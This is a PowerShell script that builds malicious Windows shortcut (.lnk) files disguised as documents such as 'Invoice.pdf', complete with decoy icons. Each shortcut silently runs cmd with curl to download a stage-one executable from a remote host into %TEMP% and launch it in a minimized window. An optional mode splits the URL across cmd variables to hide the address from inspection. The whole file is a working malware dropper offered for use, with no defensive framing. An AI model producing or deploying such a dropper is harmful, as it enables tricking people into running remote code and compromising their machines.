# make_lnk.ps1 - single-file .lnk dropper.
#
# .lnk is the one extension Explorer never shows, even with "file name
# extensions" on: "Invoice.pdf.lnk" displays as "Invoice.pdf".
#
# Two flavors:
#   (default)      cmd /c curl -fsS --retry 3 ... && if exist ... start
#   -Obfuscate     url split across cmd variables + delayed expansion
#
#   powershell -File tools\make_lnk.ps1 -Name "Invoice.pdf" \
#       -PayloadUrl "http://203.0.113.7:10013/s" -Key "prase-key"
param(
    [string]$Name = "Invoice.pdf",
    [string]$PayloadUrl = "http://127.0.0.1:10013/s",
    [string]$Key = "prase-key",
    [string]$OutDir = (Join-Path $env:USERPROFILE "Desktop"),
    [string]$PayloadName = "~rbh_stage1.exe",
    [string]$Icon = "%SystemRoot%\System32\imageres.dll,4",
    [string]$WorkDir = "$env:SystemRoot\System32",
    [int]$Retries = 3,
    [int]$ConnectTimeout = 10,
    [switch]$Obfuscate,
    # Decoy type: copies the same .ico the binder uses into OutDir and points
    # the shortcut at it, so lnk and binder look identical. Needs the ico to
    # travel with the lnk (folder/zip delivery) - a single lnk cannot embed
    # an icon, IconLocation is always a path.
    [string]$Type = "",
    [string]$IconsDir = (Join-Path $PSScriptRoot '..\src\binder\icons')
)

$ErrorActionPreference = 'Stop'

if ($Type) {
    $iconMap = @{
        pdf = 'pdf_clean.ico'; docx = 'word_clean.ico'; xlsx = 'excel_clean.ico'
        pptx = 'powerpoint_clean.ico'; ppt = 'powerpoint_clean.ico'
        png = 'png_system.ico'; mp4 = 'mp4_clean.ico'
        xml = 'shell32_doc.ico'; exe = 'shell32_doc.ico'; scr = 'shell32_doc.ico'
    }
    if (-not $iconMap.ContainsKey($Type)) { throw "unknown -Type '$Type'" }
    $icoSrc = Join-Path $IconsDir $iconMap[$Type]
    if (-not (Test-Path $icoSrc)) { throw "icon not found: $icoSrc" }
    $icoDst = Join-Path $OutDir ($Name + '.ico')
    Copy-Item -LiteralPath $icoSrc -Destination $icoDst -Force
    $Icon = $icoDst
}

$target = Join-Path $env:TEMP $PayloadName
$hdr = 'X-RBH-Key:' + $Key
# -f (fail) matters: without it a 404 body lands in the target and gets
# executed as a broken exe. --retry rides out a flaky link.
$curl = 'curl -fsS --retry ' + $Retries + ' --retry-delay 1 --connect-timeout ' + $ConnectTimeout

if ($Obfuscate) {
    # Split the URL and rebuild it at run time: the properties line never
    # shows a connectable address in one piece.
    $cut = [Math]::Max(8, [Math]::Min($PayloadUrl.Length - 4, [Math]::Floor($PayloadUrl.Length / 2) + (Get-Random -Maximum 7) - 3))
    $part1 = $PayloadUrl.Substring(0, $cut)
    $part2 = $PayloadUrl.Substring($cut)
    $arguments = '/v:on /c "set a=' + $part1 + '& set b=' + $part2 +
                 '& set o=%TEMP%\' + $PayloadName + '& ' + $curl + ' -H "' + $hdr +
                 '" -o "!o!" !a!!b! && if exist "!o!" start "" /b "!o!""'
} else {
    $arguments = '/c ' + $curl + ' -H "' + $hdr + '" -o "' + $target + '" ' + $PayloadUrl +
                 ' && if exist "' + $target + '" start "" /b "' + $target + '"'
}

$lnkPath = Join-Path $OutDir ($Name + '.lnk')
$shell = New-Object -ComObject WScript.Shell
$shortcut = $shell.CreateShortcut($lnkPath)
$shortcut.TargetPath = "$env:SystemRoot\System32\cmd.exe"
$shortcut.Arguments = $arguments
$shortcut.WorkingDirectory = $WorkDir
$shortcut.WindowStyle = 7   # minimized: the console flashes rather than sits
$shortcut.IconLocation = $Icon
$shortcut.Description = $Name
$shortcut.Save()

Write-Output ("[+] " + $lnkPath)
Write-Output ("    displays as: " + $Name)
Write-Output ("    runs: " + $arguments)
